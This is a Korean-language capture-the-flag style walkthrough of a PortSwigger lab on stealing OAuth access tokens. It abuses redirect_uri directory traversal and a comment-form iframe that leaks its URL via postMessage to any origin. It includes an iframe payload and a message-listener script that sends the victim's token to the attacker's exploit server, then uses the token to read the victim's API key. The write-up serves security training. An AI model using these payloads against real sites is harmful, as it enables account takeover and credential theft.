# 프록시 페이지로 OAuth 액세스 토큰 탈취하기

- 원문: [Lab](https://portswigger.net/web-security/oauth/lab-oauth-stealing-oauth-access-tokens-via-a-proxy-page)
- 난이도: 🔴 고급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

프록시 페이지로 OAuth 액세스 토큰 탈취.

## 풀이

`redirect_uri`가 디렉터리 트래버설에 취약해 토큰을 블로그 내부 페이지로 보낼 수 있다. 댓글 폼 iframe이 `postMessage(*)`로 `window.location.href`를 부모에 보내는 것을 프록시로 악용한다.

1. OAuth 플로우에서 `redirect_uri`가 트래버설 가능함을 확인한다.
2. 댓글 폼(`/post/comment/comment-form`)이 iframe으로 포함되고, `postMessage`로 자기 URL을 임의 출처(`*`)에 보냄을 확인(프록시 페이지).
3. 익스플로잇 서버에 인가 요청 iframe을 만들되 `redirect_uri`를 트래버설로 댓글 폼으로 돌린다:

```html
<iframe src="https://oauth-YOUR-OAUTH-SERVER-ID.oauth-server.net/auth?client_id=YOUR-LAB-CLIENT_ID&redirect_uri=https://YOUR-LAB-ID.web-security-academy.net/oauth-callback/../post/comment/comment-form&response_type=token&nonce=-1552239120&scope=openid%20profile%20email"></iframe>
```

4. 아래에 web message를 받아 로그로 보내는 스크립트 추가:

```html
<script>
window.addEventListener('message', function(e) {
  fetch("/" + encodeURIComponent(e.data.data))
}, false)
</script>
```

5. 저장·전달 후 access log에서 프래그먼트의 access token을 복사한다.
6. `GET /me`의 `Authorization: Bearer`를 그 토큰으로 바꿔 피해자 데이터(API 키)를 얻어 제출.

## 포인트

- 트래버설로 토큰을 "프록시 페이지"(postMessage를 `*`로 보내는 iframe)에 착지시키면, 그 web message로 토큰 프래그먼트를 탈취할 수 있다.
